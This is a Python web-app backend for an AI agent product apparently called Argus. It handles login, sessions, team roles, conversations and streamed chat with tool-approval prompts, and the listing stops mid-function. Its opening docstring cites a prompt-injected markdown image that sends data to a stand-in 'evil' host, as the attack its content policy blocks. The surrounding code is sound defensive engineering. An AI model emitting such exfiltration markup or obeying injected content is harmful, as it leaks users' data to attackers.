"""Argus web app backend.  `argus-web` -> http://127.0.0.1:7860

Security model for the browser surface:
  * Login: one-time magic link printed in your terminal, or the generated password. Sessions are random
    256-bit tokens in an HttpOnly + SameSite=Strict cookie; only their SHA-256 is stored (encrypted).
  * Every request: Host allow-list (stops DNS rebinding). Every API mutation: same-origin Origin header and a
    custom X-Argus header (a cross-site page can send neither without a CORS preflight, which we never allow).
  * Strict Content-Security-Policy: scripts/styles/images only from this server. Markdown images pointing
    anywhere else are stripped client-side and blocked by CSP, so a prompt-injected "![](https://evil/?data=...)"
    cannot exfiltrate anything.
  * Approvals: risky tools pause and show you an approval card; no answer within 5 minutes = denied.
  * Uploads land in the sandbox workspace; only files from there can be attached.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import os
import queue
import re
import secrets
import subprocess
import threading
import time
import uuid
from collections import deque
from datetime import datetime
from pathlib import Path

import uvicorn
from fastapi import FastAPI, File, Request, UploadFile
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse, RedirectResponse, Response, StreamingResponse

from .. import agentskills, auth, business, connectors, documents, limits, models, reports, runtime, sandbox, security, skills, social, team
from ..agent import Agent
from ..config import load_config
from ..personal import PROFILE_FIELDS
from ..personas import list_personas

STATIC = Path(__file__).parent / "static"
CFG = load_config()
skills.configure(CFG)
auth.setup_env(CFG)

app = FastAPI(title="Argus", docs_url=None, redoc_url=None, openapi_url=None)
STATE = {"hosts": {"127.0.0.1:7860", "localhost:7860"}, "origins": {"http://127.0.0.1:7860", "http://localhost:7860"},
         "base": "http://127.0.0.1:7860", "secure": False}
COOKIE = "argus_session"
SESSION_TTL = 30 * 86400
MAGIC: dict[str, float] = {}
LOGIN_FAILS: deque = deque()
UPLOADS = Path(CFG["data_dir"]) / "workspace" / ".uploads"
UPLOADS.mkdir(parents=True, exist_ok=True)
IMAGES = Path(CFG["data_dir"]) / "images"

CSP = ("default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data: blob:; font-src 'self'; "
       "connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'")
SEC_HEADERS = {"Content-Security-Policy": CSP, "X-Content-Type-Options": "nosniff", "X-Frame-Options": "DENY",
               "Referrer-Policy": "no-referrer", "Cross-Origin-Opener-Policy": "same-origin",
               "Cross-Origin-Resource-Policy": "same-origin",
               "Permissions-Policy": "camera=(), microphone=(), geolocation=(), payment=(), usb=()"}


def st():
    return skills.store()


# --------------------------------------------------------------------------- sessions

def _h(token: str) -> str:
    return hashlib.sha256(token.encode()).hexdigest()


def _exp(v) -> float:
    return v if isinstance(v, (int, float)) else float((v or {}).get("exp", 0))


def new_session(user: str = "owner") -> str:
    """A sign-in for one person. Old sessions (a bare expiry time) belong to the owner."""
    token = secrets.token_urlsafe(32)
    sessions = {k: v for k, v in (st().get("web_sessions", {}) or {}).items() if _exp(v) > time.time()}
    sessions[_h(token)] = {"exp": time.time() + SESSION_TTL, "user": user, "at": time.time()}
    st().put("web_sessions", sessions)
    return token


def session_user(token: str | None) -> dict | None:
    """The person signed in with this session cookie, or None."""
    from argus import people

    if not token:
        return None
    v = (st().get("web_sessions", {}) or {}).get(_h(token))
    if not v or _exp(v) <= time.time():
        return None
    uid = "owner" if isinstance(v, (int, float)) else v.get("user", "owner")
    if not people.session_valid(uid, 0 if isinstance(v, (int, float)) else v.get("at", 0)):
        return None
    return people.get(uid)


def valid_session(token: str | None) -> bool:
    return session_user(token) is not None


def end_session(token: str | None) -> None:
    sessions = st().get("web_sessions", {}) or {}
    sessions.pop(_h(token or ""), None)
    st().put("web_sessions", sessions)


def magic_link(port: int) -> str:
    token = secrets.token_urlsafe(24)
    MAGIC[_h(token)] = time.time() + 600
    return f"{STATE['base']}/auth/magic?t={token}"


def _set_cookie(resp, token: str):
    resp.set_cookie(COOKIE, token, max_age=SESSION_TTL, httponly=True, samesite="strict", path="/", secure=STATE["secure"])
    return resp


# --------------------------------------------------------------------------- middleware

# The OAuth callback is reached from the provider's site, so the SameSite=Strict session cookie isn't sent with it.
# It is safe without one: it only accepts a single-use state that a signed-in session created minutes earlier.
PUBLIC = {"/login", "/invite", "/api/invite/info", "/api/invite/accept", "/api/login", "/api/login/info", "/api/login/reveal", "/api/login/link", "/auth/magic", "/favicon.svg", "/api/oauth/reddit/callback",
          "/api/oauth/mcp/callback"}


@app.middleware("http")
async def guard(request: Request, call_next):
    if request.headers.get("host", "") not in STATE["hosts"]:
        return JSONResponse({"error": "host not allowed"}, status_code=421)
    path = request.url.path
    if request.method not in ("GET", "HEAD"):
        if request.headers.get("origin") not in STATE["origins"] or request.headers.get("x-argus") != "1":
            return JSONResponse({"error": "cross-site request blocked"}, status_code=403)
    public = path in PUBLIC or path.startswith("/p/") or path.startswith("/static/login") or path.startswith("/static/vendor/") or path == "/static/app.css"
    user = None if public else session_user(request.cookies.get(COOKIE))
    if not public and not user:
        if path.startswith("/api/"):
            return JSONResponse({"error": "not signed in"}, status_code=401)
        return RedirectResponse("/login", status_code=303)
    request.state.user = user or {}
    if user:
        from argus import people

        if not people.allowed(user, request.method, path):
            return JSONResponse({"error": f"Your role ({user['role']}) can't do this. Ask the owner or an admin."},
                                status_code=403)
    resp = await call_next(request)
    for k, v in SEC_HEADERS.items():
        resp.headers.setdefault(k, v)
    if STATE["secure"]:
        resp.headers.setdefault("Strict-Transport-Security", "max-age=31536000")
    if path.startswith("/api/"):
        resp.headers["Cache-Control"] = "no-store"
    elif path.startswith("/static/") or path in ("/", "/favicon.svg"):
        resp.headers["Cache-Control"] = "no-cache"  # always revalidate, so updates show up immediately
    return resp


# --------------------------------------------------------------------------- pages & login

def _page(name: str) -> HTMLResponse:
    """A page with ?v=<version> on its scripts and styles, so an updated app never runs yesterday's cached files."""
    from argus import __version__

    html = (STATIC / name).read_text().replace("__V__", __version__)
    return HTMLResponse(html, headers={"Cache-Control": "no-cache"})


@app.get("/")
def index():
    return _page("index.html")


@app.get("/login")
def login_page():
    return _page("login.html")


@app.get("/favicon.svg")
def favicon():
    return FileResponse(STATIC / "favicon.svg", media_type="image/svg+xml")


@app.get("/static/{name:path}")
def static(name: str):
    p = (STATIC / name).resolve()
    if STATIC.resolve() not in p.parents or not p.is_file():
        return JSONResponse({"error": "not found"}, status_code=404)
    return FileResponse(p)


@app.post("/api/login")
async def login(request: Request):
    now = time.monotonic()
    while LOGIN_FAILS and now - LOGIN_FAILS[0] > 300:
        LOGIN_FAILS.popleft()
    if len(LOGIN_FAILS) >= 10:
        return JSONResponse({"error": "Too many attempts. Wait a few minutes."}, status_code=429)
    body = await request.json()
    name = str(body.get("name") or "").strip()
    if name:  # a person you invited
        from argus import people

        u = await asyncio.to_thread(people.verify, name, str(body.get("password", "")))
        if not u:
            LOGIN_FAILS.append(now)
            await asyncio.sleep(0.6)
            return JSONResponse({"error": "Wrong name or password."}, status_code=401)
        security.AuditLog(st()).record("web_sign_in", person=u["name"], role=u["role"])
        return _set_cookie(JSONResponse({"ok": True}), new_session(u["id"]))
    if not secrets.compare_digest(str(body.get("password", "")).encode(), st().secret("web_password").encode()):
        LOGIN_FAILS.append(now)
        await asyncio.sleep(0.6)
        return JSONResponse({"error": "Wrong password."}, status_code=401)
    return _set_cookie(JSONResponse({"ok": True}), new_session())


@app.get("/auth/magic")
def magic(t: str = ""):
    exp = MAGIC.pop(_h(t), None)
    if not exp or exp < time.time():
        return RedirectResponse("/login?expired=1", status_code=303)
    return _set_cookie(RedirectResponse("/", status_code=303), new_session())


@app.post("/api/logout")
def logout(request: Request):
    end_session(request.cookies.get(COOKIE))
    resp = JSONResponse({"ok": True})
    resp.delete_cookie(COOKIE, path="/")
    return resp


# --------------------------------------------------------------------------- people (shared team mode)

@app.get("/invite")
def invite_page():
    return _page("invite.html")


@app.get("/api/invite/info")
def invite_info(t: str = ""):
    from argus import people

    i = people.invite_info(t)
    if not i:
        return JSONResponse({"error": "This invite has expired or was already used. Ask for a new one."}, status_code=404)
    return {**i, "team": (skills.personal().profile() or {}).get("company") or ""}


@app.post("/api/invite/accept")
async def invite_accept(request: Request):
    from argus import people

    now = time.monotonic()
    while LOGIN_FAILS and now - LOGIN_FAILS[0] > 300:
        LOGIN_FAILS.popleft()
    if len(LOGIN_FAILS) >= 10:
        return JSONResponse({"error": "Too many attempts. Wait a few minutes."}, status_code=429)
    body = await request.json()
    try:
        u = await asyncio.to_thread(people.accept, str(body.get("token", "")), str(body.get("name", "")), str(body.get("password", "")))
    except people.PeopleError as e:
        LOGIN_FAILS.append(now)
        return _err(e)
    security.AuditLog(st()).record("person_joined", person=u["name"], role=u["role"])
    return _set_cookie(JSONResponse({"ok": True}), new_session(u["id"]))


def _people_list():
    from argus import people

    return {"people": [people.public(u) for u in people.people()], "invites": people.invites(),
            "public": bool(STATE["secure"]), "roles": ["admin", "member", "viewer"]}


@app.get("/api/people")
def people_list():
    return _people_list()


@app.post("/api/people/invite")
async def people_invite(request: Request):
    from argus import people

    body = await request.json()
    me = _me(request)
    if body.get("role") == "admin" and me.get("role") != "owner":
        return _err(ValueError("Only the owner can invite admins."), 403)
    try:
        token = people.invite(str(body.get("role") or "member"), bool(body.get("can_approve")), by=me.get("id", "owner"),
                              note=str(body.get("note") or ""))
    except people.PeopleError as e:
        return _err(e)
    security.AuditLog(st()).record("person_invited", role=body.get("role"), by=me.get("name"))
    return {**_people_list(), "url": f"{STATE['base']}/invite?t={token}"}


@app.patch("/api/people/{uid}")
async def people_edit(uid: str, request: Request):
    from argus import people

    body = await request.json()
    me = _me(request)
    target = people.get(uid)
    if not target:
        return _err(ValueError("No such person."), 404)
    if me.get("role") != "owner" and (target["role"] == "admin" or body.get("role") == "admin"):
        return _err(ValueError("Only the owner can change admins."), 403)
    try:
        if "role" in body:
            people.set_role(uid, str(body["role"]), body.get("can_approve"))
        elif "can_approve" in body:
            people.set_role(uid, target["role"], bool(body["can_approve"]))
        if "disabled" in body:
            people.set_disabled(uid, bool(body["disabled"]))
    except people.PeopleError as e:
        return _err(e)
    security.AuditLog(st()).record("person_changed", person=target.get("name"), by=me.get("name"),
                                   change={k: body[k] for k in ("role", "can_approve", "disabled") if k in body})
    return _people_list()


@app.delete("/api/people/{uid}")
def people_remove(uid: str, request: Request):
    from argus import people

    me = _me(request)
    target = people.get(uid)
    if not target:
        return _err(ValueError("No such person."), 404)
    if me.get("role") != "owner" and target["role"] == "admin":
        return _err(ValueError("Only the owner can remove admins."), 403)
    try:
        people.remove(uid)
    except people.PeopleError as e:
        return _err(e)
    security.AuditLog(st()).record("person_removed", person=target.get("name"), by=me.get("name"))
    return _people_list()


@app.delete("/api/people/invites/{iid}")
def people_revoke(iid: str):
    from argus import people

    people.revoke_invite(iid)
    return _people_list()


@app.post("/api/me/password")
async def my_password(request: Request):
    from argus import people

    me = _me(request)
    if me.get("id") == "owner":
        return _err(ValueError("Use Settings > Security to change the owner's password."))
    body = await request.json()
    try:
        people.set_password(me["id"], str(body.get("new", "")), current=str(body.get("current", "")))
    except people.PeopleError as e:
        return _err(e)
    return {"ok": True}


@app.post("/api/quit")
def quit_app():
    """Desktop app only: stop Argus (it has no terminal to press Ctrl+C in). Needs a signed-in, same-origin request."""
    if not STATE.get("desktop"):
        return JSONResponse({"error": "Only the desktop app can be quit from here."}, status_code=403)
    threading.Timer(0.5, lambda: os._exit(0)).start()
    return {"ok": True}


MIN_PASSWORD = 12


def password_chosen() -> bool:
    """False until you pick your own password; before that Argus uses a random one it generated."""
    return bool((st().get("web_meta", {}) or {}).get("password_chosen"))


def save_password(new: str) -> str | None:
    """Store your password. Returns an error message, or None when it was saved."""
    if len(new) < MIN_PASSWORD:
        return f"Use at least {MIN_PASSWORD} characters. A few random words work well."
    s = st().get("secrets", {})
    s["web_password"] = new
    st().put("secrets", s)
    meta = st().get("web_meta", {}) or {}
    meta["password_chosen"] = True
    st().put("web_meta", meta)
    return None


HELP_HITS: deque = deque()  # rate limit for the sign-in helpers below


def _local_request(request: Request) -> bool:
    """A browser on this computer, talking to a loopback-only Argus (never behind --public-url).

    A tunnel or proxy (ngrok, Tailscale serve, Cloudflare) also connects from 127.0.0.1, so requests carrying
    forwarding headers don't count as local. The guard has already required a loopback Origin.
    """
    host = (request.client.host if request.client else "") or ""
    forwarded = any(h in request.headers for h in ("x-forwarded-for", "forwarded", "x-real-ip", "cf-connecting-ip",
                                                   "x-forwarded-host", "true-client-ip"))
    return not STATE["secure"] and not forwarded and host in ("127.0.0.1", "::1")


def _help_allowed(request: Request) -> bool:
    now = time.monotonic()
    while HELP_HITS and now - HELP_HITS[0] > 300:
        HELP_HITS.popleft()
    if len(HELP_HITS) >= 6:
        return False
    HELP_HITS.append(now)
    return True


def terminal_command(flag: str = "--show-password") -> str:
    """The exact command for THIS install: same program and, if set, the same data folder and config.

    Plain `argus-web --show-password` reads ~/.argus; an install started with ARGUS_DATA_DIR (a second copy, a trial)
    keeps its password elsewhere, so the generic command shows the wrong password.
    """
    import shlex
    import sys

    if runtime.FROZEN:  # the desktop app: its own executable takes the same flags
        exe = Path(sys.executable)
    elif Path(sys.argv[0]).name.startswith("argus-web"):
        exe = Path(sys.argv[0]).resolve()
    else:
        exe = Path(sys.executable).parent / ("argus-web.exe" if runtime.WINDOWS else "argus-web")
    envs = {k: os.environ[k] for k in ("ARGUS_DATA_DIR", "ARGUS_CONFIG") if os.environ.get(k)}
    if runtime.WINDOWS:  # PowerShell
        q = lambda s: "'" + str(s).replace("'", "''") + "'"
        return "".join(f"$env:{k}={q(v)}; " for k, v in envs.items()) + f"& {q(exe)} {flag}"
    env = " ".join(f"{k}={shlex.quote(v)}" for k, v in envs.items())
    return f"{env + ' ' if env else ''}{shlex.quote(str(exe))} {flag}"


@app.get("/api/login/info")
def login_info(request: Request):
    """For the sign-in page. Says whether this is the first visit; on this computer it also gives the exact terminal
    command for this install and whether the first-run password may be shown. Never the password itself."""
    info = {"first_run": not password_chosen()}
    if _local_request(request):
        info.update(local=True, command=terminal_command(), set_command=terminal_command("--set-password"),
                    can_reveal=not password_chosen())
    return info


@app.post("/api/login/reveal")
async def login_reveal(request: Request):
    """First run only: show the password Argus generated, to a browser on this computer.

    Allowed only while you haven't chosen your own password, only over loopback (never with --public-url), only
    same-origin (the guard checks Origin and X-Argus), rate-limited and written to the audit log. A password you
    chose is never shown here.
    """
    if not _local_request(request) or password_chosen():
        return JSONResponse({"error": "Not available. Use the terminal command instead."}, status_code=403)
    if not _help_allowed(request):
        return JSONResponse({"error": "Too many requests. Wait a few minutes."}, status_code=429)
    security.AuditLog(st()).record("web_password_revealed", where="sign-in page, first run")
    return {"password": st().secret("web_password")}


@app.post("/api/login/link")
async def login_new_link(request: Request):
    """Print a fresh one-time sign-in link in the terminal where argus-web runs. Nothing is sent to the browser."""
    if not _local_request(request):
        return JSONResponse({"error": "Not available here."}, status_code=403)
    if not _help_allowed(request):
        return JSONResponse({"error": "Too many requests. Wait a few minutes."}, status_code=429)
    print(f"\n  🔑 New one-time sign-in link (valid 10 min, single use):\n  {magic_link(0)}\n", flush=True)
    return {"ok": True}


@app.post("/api/password")
async def change_password(request: Request):
    body = await request.json()
    if not secrets.compare_digest(str(body.get("current", "")).encode(), st().secret("web_password").encode()):
        return JSONResponse({"error": "Current password is wrong."}, status_code=401)
    err = save_password(str(body.get("new", "")))
    if err:
        return JSONResponse({"error": err}, status_code=400)
    st().put("web_sessions", {})
    return {"ok": True}


@app.post("/api/password/setup")
async def setup_password(request: Request):
    """First run: you're signed in (with the terminal link) and choose your own password. Only works once;
    after that, changing it needs the current password."""
    if password_chosen():
        return JSONResponse({"error": "You already chose a password. Change it under Security."}, status_code=409)
    err = save_password(str((await request.json()).get("new", "")))
    if err:
        return JSONResponse({"error": err}, status_code=400)
    st().put("web_sessions", {})  # sign out every other browser, keep this one signed in
    return _set_cookie(JSONResponse({"ok": True}), new_session())


# --------------------------------------------------------------------------- state / brains

def _brain(groups: list[dict] | None = None) -> str | None:
    """Your chosen brain if it's still connected, otherwise the first featured model."""
    groups = models.picker() if groups is None else groups
    saved = (st().get("prefs", {}) or {}).get("brain")
    if saved == "claude-code" and any(g["id"] == "claude" for g in groups):
        saved = "claude-code/opus"  # older choice "your plan's default": shown as Claude's default model
    if saved and models.is_allowed(saved, groups):
        return saved
    return next((g["models"][0]["value"] for g in groups if g["models"]), None)


# The sidebar menu is yours: show, hide and reorder the built-in pages, and add your own entries, such as a chat
# with Argus for one purpose (its own persona and opening instructions), a teammate, or one project's board.
BUILTIN_MENU = ("chat", "team", "board", "approvals", "drive", "leads", "browser", "graph", "autopilot", "settings")
# The menu is for your work. The engine (goals, watches, the graph, learning, models) runs by itself: its pages live
# under Settings and on the Board, and the browser opens by itself when an agent uses it.
MENU_SHOWN = {"chat", "team", "board", "approvals", "drive"}
ENGINE_PAGES = {"browser", "graph", "autopilot"}
DEFAULT_MENU = [{"id": v, "kind": "view", "show": v in MENU_SHOWN} for v in BUILTIN_MENU]
MENU_KINDS = {"view", "chat", "mate", "board"}


def _clean_menu(items, new_shown: bool = False) -> list[dict] | None:
    import re

    if not isinstance(items, list) or len(items) > 30:
        return None
    out, seen = [], set()
    word = lambda v, n: str(v or "").strip()[:n]
    for it in items:
        if not isinstance(it, dict) or it.get("kind") not in MENU_KINDS:
            return None
        kind = it["kind"]
        iid = word(it.get("id"), 40)
        if kind == "view":
            if iid not in BUILTIN_MENU:
                return None
        elif not re.fullmatch(r"c_[a-z0-9]{4,16}", iid):
            return None
        if iid in seen:
            return None
        seen.add(iid)
        e = {"id": iid, "kind": kind, "show": bool(it.get("show", True))}
        if kind != "view":
            e["label"] = word(it.get("label"), 40) or "Untitled"
            e["icon"] = word(it.get("icon"), 20) if re.fullmatch(r"[a-z-]{1,20}", str(it.get("icon") or "")) else "message"
        if kind == "chat":
            e["persona"] = word(it.get("persona"), 40)
            e["prompt"] = word(it.get("prompt"), 2000)
        elif kind == "mate":
            e["agent"] = word(it.get("agent"), 40)
        elif kind == "board":
            e["project"] = word(it.get("project"), 40)
        out.append(e)
    for v in BUILTIN_MENU:  # built-ins can be hidden, never lost
        if v not in seen:  # missing from a menu you save: hidden. Missing from one saved by an older Argus: new, shown
            out.append({"id": v, "kind": "view", "show": new_shown and v in MENU_SHOWN})
    return out


def _menu() -> list[dict]:
    saved = (st().get("prefs", {}) or {}).get("menu")
    out = _clean_menu(saved, new_shown=True) or [dict(m) for m in DEFAULT_MENU]
    if isinstance(saved, list) and not any(isinstance(m, dict) and m.get("id") == "drive" for m in saved):
        for m in out:  # a menu saved before Drive existed: the engine's pages move out of the menu, once
            if m["id"] in ENGINE_PAGES:
                m["show"] = False
    return out


@app.post("/api/menu")
async def save_menu(request: Request):
    body = await request.json()
    items = DEFAULT_MENU if body.get("reset") else _clean_menu(body.get("items"))
    if items is None:
        return JSONResponse({"error": "That menu doesn't look right."}, status_code=400)
    p = st().get("prefs", {}) or {}
    p["menu"] = items
    st().put("prefs", p)
    return {"ok": True, "menu": _menu()}


def _me(request: Request) -> dict:
    return getattr(request.state, "user", None) or {"id": "owner", "role": "owner", "can_approve": True}


@app.get("/api/state")
def state(request: Request):
    out = _state()
    me = _me(request)
    out["me"] = {k: me.get(k) for k in ("id", "name", "role", "can_approve")}
    if me.get("role") != "owner":  # the owner's profile, keys and memory are theirs alone
        out.update(profile={"name": me.get("name")}, saved_keys=[], kb_count=0, memory_count=0)
    return out


def _state():
    groups = models.picker()
    prof = skills.personal().profile()
    return {
        "providers": groups,
        "brains": [{"value": v, "label": l} for v, l in models.flat(groups)],
        "brain": _brain(groups),
        "brain_chosen": bool((st().get("prefs", {}) or {}).get("brain")),
        "personas": list_personas(CFG.get("personas")),
        "persona": (st().get("prefs", {}) or {}).get("persona", CFG["persona"]),
        "profile": prof,
        "profile_fields": PROFILE_FIELDS,
        "sandbox": sandbox.pick_backend(CFG),
        "claude_installed": bool(auth.shutil.which("claude")),
        "api_providers": list(auth.API_KEY_ENV),
        "saved_keys": auth.saved_api_keys(),
        "kb_count": len(skills.personal().kb_sources()),
        "memory_count": len(skills.personal().memories()),
        "outbox_pending": sum(1 for i in business.outbox() if i["status"] == "pending"),
        "password_chosen": password_chosen(), "desktop": bool(STATE.get("desktop")),
        "effort": (st().get("prefs", {}) or {}).get("effort", ""),
        "efforts": list(auth.EFFORTS),
        "menu": _menu(),
    }


@app.get("/api/models/{provider_id}")
def provider_models(provider_id: str):
    """Every model of one connected provider, for "More models" in the brain menu."""
    return {"models": models.all_models(provider_id[:40])}


@app.post("/api/prefs")
async def prefs(request: Request):
    body = await request.json()
    p = st().get("prefs", {}) or {}
    for k in ("brain", "persona", "theme"):
        if k in body and isinstance(body[k], str) and len(body[k]) < 200:
            p[k] = body[k]
    if "effort" in body and body["effort"] in ("", *auth.EFFORTS):
        p["effort"] = body["effort"]
    st().put("prefs", p)
    return {"ok": True}


FLOWS: dict[str, auth.LoginFlow] = {}


@app.post("/api/auth/claude/start")
async def claude_start():
    cs = await asyncio.to_thread(auth.claude_status, True)
    if not cs["installed"]:
        return {"error": "Claude Code isn't installed on this computer."}
    if cs["loggedIn"]:
        await prefs_set("brain", "claude-code")  # already signed in: connecting means "use Claude"
        return {"signed_in": True}
    if "claude" in FLOWS:
        FLOWS.pop("claude").cancel()
    flow = FLOWS["claude"] = auth.claude_login()
    url = await asyncio.to_thread(flow.wait_for_link)
    return {"url": url} if url else {"error": "Couldn't start sign-in. Run `claude auth login` in a terminal."}


@app.post("/api/auth/claude/code")
async def claude_code(request: Request):
    code = str((await request.json()).get("code", "")).strip()
    flow = FLOWS.get("claude")
    if not flow or flow.done():
        return {"error": "Start the Claude sign-in first."}
    if not re.fullmatch(r"[A-Za-z0-9_\-#.~]{8,512}", code):
        return {"error": "That doesn't look like a Claude sign-in code."}
    flow.send(code)
    await asyncio.to_thread(flow.wait, 30)
    if (await asyncio.to_thread(auth.claude_status, True))["loggedIn"]:
        FLOWS.pop("claude", None)
        await prefs_set("brain", "claude-code")
        return {"signed_in": True}
    return {"error": "Sign-in didn't complete. Check the code and try again.", "log": "\n".join(flow.lines[-3:])}


@app.post("/api/auth/chatgpt/start")
async def chatgpt_start():
    if auth.chatgpt_status():
        await prefs_set("brain", "chatgpt/gpt-5.4")
        return {"signed_in": True}
    if "chatgpt" in FLOWS:
        FLOWS.pop("chatgpt").cancel()
    flow = FLOWS["chatgpt"] = auth.chatgpt_login()
    url = await asyncio.to_thread(flow.wait_for_link, 20)
    return {"url": url, "code": flow.code()} if url else {"error": "Couldn't start ChatGPT sign-in."}


@app.get("/api/auth/chatgpt/check")
async def chatgpt_check():
    if auth.chatgpt_status():
        await prefs_set("brain", "chatgpt/gpt-5.4")
        return {"signed_in": True}
    return {"signed_in": False}


@app.post("/api/auth/apikey")
async def apikey(request: Request):
    body = await request.json()
    env = auth.API_KEY_ENV.get(body.get("provider", ""))
    if not env:
        return {"error": "Unknown provider."}
    key = str(body.get("key", "")).strip()
    auth.save_api_key(env, key)
    if key:
        model = auth.default_model_for_env(env)
        if model:
            await prefs_set("brain", model)
    return {"ok": True}


async def prefs_set(k, v):
    p = st().get("prefs", {}) or {}
    p[k] = v
    st().put("prefs", p)


# --------------------------------------------------------------------------- conversations

def _index() -> list[dict]:
    return st().get("conversations", []) or []


def _mine(request: Request) -> str:
    return _me(request).get("id") or "owner"


def _owns(c: dict | None, uid: str) -> bool:
    return bool(c) and (c.get("user") or "owner") == uid


def _save_conv(conv: dict) -> None:
    conv["updated"] = datetime.now().isoformat(timespec="seconds")
    st().put(f"conv-{conv['id']}", conv)
    idx = [c for c in _index() if c["id"] != conv["id"]]
    idx.insert(0, {"id": conv["id"], "title": conv["title"], "updated": conv["updated"], "purpose": conv.get("purpose"),
                   **({"user": conv["user"]} if conv.get("user", "owner") != "owner" else {})})
    st().put("conversations", idx[:500])


def _load_conv(cid: str) -> dict | None:
    if not re.fullmatch(r"[a-f0-9]{16}", cid or ""):
        return None
    return st().get(f"conv-{cid}")


@app.get("/api/conversations")
def conversations(request: Request):
    uid = _mine(request)
    return [c for c in _index() if (c.get("user") or "owner") == uid]


@app.get("/api/conversations/{cid}")
def conversation(cid: str, request: Request):
    c = _load_conv(cid)
    if not _owns(c, _mine(request)):
        return JSONResponse({"error": "not found"}, status_code=404)
    return {"id": c["id"], "title": c["title"], "display": c.get("display", []), "model": c.get("model"), "purpose": c.get("purpose")}


@app.patch("/api/conversations/{cid}")
async def rename(cid: str, request: Request):
    c = _load_conv(cid)
    if not _owns(c, _mine(request)):
        return JSONResponse({"error": "not found"}, status_code=404)
    c["title"] = str((await request.json()).get("title", ""))[:120] or c["title"]
    _save_conv(c)
    return {"ok": True}


@app.delete("/api/conversations/{cid}")
def delete_conv(cid: str, request: Request):
    if not re.fullmatch(r"[a-f0-9]{16}", cid):
        return JSONResponse({"error": "bad id"}, status_code=400)
    if not _owns(_load_conv(cid), _mine(request)):
        return JSONResponse({"error": "not found"}, status_code=404)
    (Path(CFG["data_dir"]) / f"conv-{cid}.enc").unlink(missing_ok=True)
    st().put("conversations", [c for c in _index() if c["id"] != cid])
    return {"ok": True}


# --------------------------------------------------------------------------- chat (streaming + live approvals)

PENDING: dict[str, dict] = {}
RUNS: dict[str, dict] = {}
URL_RE = re.compile(r"https?://[^\s<>\"')\]]+")


def _strip(result: str) -> str:
    r = re.sub(r"^<untrusted_content[^>]*>\n?", "", result.strip())
    return re.sub(r"\n?</untrusted_content>\n?" + re.escape(security.UNTRUSTED_NOTICE) + r"\s*$", "", r)


def _sources(result: str) -> list[str]:
    seen = []
    for u in URL_RE.findall(result):
        u = u.rstrip(".,;")
        if u not in seen and "duckduckgo.com/y.js" not in u:
            seen.append(u)
    return seen[:12]


@app.post("/api/chat")
async def chat(request: Request):
    body = await request.json()
    text = str(body.get("message", "")).strip()
    if not text:
        return JSONResponse({"error": "empty message"}, status_code=400)
    model = str(body.get("model") or "") or _brain()
    if not model:
        return JSONResponse({"error": "Sign in to a brain first."}, status_code=400)
    if not models.is_allowed(model):
        return JSONResponse({"error": "That brain isn't connected. Pick one from the brain menu."}, status_code=400)
    attachments = []
    for a in body.get("attachments", [])[:10]:
        p = Path(str(a)).resolve()
        if UPLOADS.resolve() in p.parents and p.is_file():
            attachments.append(str(p))
    me = _me(request)
    cid = body.get("conversation_id")
    conv = _load_conv(cid) if cid else None
    if conv and not _owns(conv, me.get("id", "owner")):
        conv = None
    if not conv:
        conv = {"id": uuid.uuid4().hex[:16], "title": text[:60] + ("…" if len(text) > 60 else ""),
                "created": datetime.now().isoformat(timespec="seconds"), "messages": [], "display": [],
                "tainted": False, "claude_session": None}
        if me.get("id", "owner") != "owner":
            conv["user"] = me["id"]
        item = next((m for m in _menu() if m["kind"] == "chat" and m["id"] == str(body.get("purpose") or "")), None)
        if item:
            conv["purpose"] = item["id"]
    persona = str(body.get("persona") or CFG["persona"])
    if body.get("deep"):
        text = f"Use deep_search to research this thoroughly, then give a well-structured, cited answer:\n\n{text}"
    q: queue.Queue = queue.Queue()
    run = RUNS[conv["id"]] = {"stop": False}

    def approver(tool: str, args: str, reason: str) -> bool:
        if not me.get("can_approve"):  # a member who can't approve: the action is refused, never silently allowed
            q.put({"type": "blocked", "reason": f"{tool} needs approval, and your role can't approve. Ask the owner or an admin."})
            return False
        rid = uuid.uuid4().hex
        ev = threading.Event()
        PENDING[rid] = {"event": ev, "allow": False, "conv": conv["id"], "user": me.get("id", "owner")}
        q.put({"type": "approval", "id": rid, "tool": tool, "args": security.redact(args)[:4000], "reason": reason})
        ev.wait(300)
        item = PENDING.pop(rid, {})
        q.put({"type": "approval_done", "id": rid, "allow": bool(item.get("allow"))})
        return bool(item.get("allow"))

    def worker():
        effort = (st().get("prefs", {}) or {}).get("effort", "")
        purpose = next((m.get("prompt", "") for m in _menu() if m["kind"] == "chat" and m["id"] == conv.get("purpose")), "")
        cfg = {**CFG, "model": model, "persona": persona, "think": bool(body.get("think")), "effort": effort, "purpose": purpose}
        cfg.update(team.authority_cfg(business.authority(), cfg))  # the owner's "how much may Argus do alone" setting
        if me.get("id", "owner") != "owner":  # someone else: no access to the owner's personal side
            from argus import people

            cfg.update(only_tools=people.chat_tools(list(skills.enabled_skills(cfg))), auto_memory=False,
                       save_sessions=False, guest_name=me.get("name") or "a teammate")
        agent = Agent(cfg, approver=approver)
        agent.messages = conv.get("messages", [])
        agent.tainted = bool(conv.get("tainted"))
        agent.claude_session = conv.get("claude_session")
        user_turn = {"role": "user", "content": str(body.get("message", "")), "files": [Path(a).name.split("-", 1)[-1] for a in attachments],
                     "deep": bool(body.get("deep"))}
        turn = {"role": "assistant", "content": "", "steps": [], "images": [], "model": model}
        q.put({"type": "conversation", "id": conv["id"], "title": conv["title"]})
        try:
            for ev in agent.chat(text, attachments):
                if run["stop"]:
                    q.put({"type": "error", "text": "Stopped."})
                    break
                t = ev["type"]
                if t == "text":
                    turn["content"] += ev["text"]
                    q.put(ev)
                elif t == "reasoning":
                    q.put(ev)
                elif t == "tool_call":
                    step = {"name": ev["name"], "args": security.redact(ev["args"])[:600], "status": "running"}
                    turn["steps"].append(step)
                    q.put({"type": "tool_call", "name": step["name"], "args": step["args"]})
                elif t == "tool_result":
                    res = ev["result"]
                    step = next((s for s in turn["steps"] if s["status"] == "running"), None)
                    imgs = [f"/api/images/{Path(m).name}" for m in re.findall(r"Image saved: (\S+\.png)", res)]
                    turn["images"] += imgs
                    info = {"preview": _strip(res)[:1500], "sources": _sources(res), "images": imgs}
                    if step:
                        step.update(status="done", **info)
                    q.put({"type": "tool_result", "name": ev["name"] or (step or {}).get("name", ""), **info})
                elif t == "blocked":
                    step = next((s for s in turn["steps"] if s["status"] == "running"), None)
                    if step:
                        step.update(status="blocked", reason=ev["reason"])
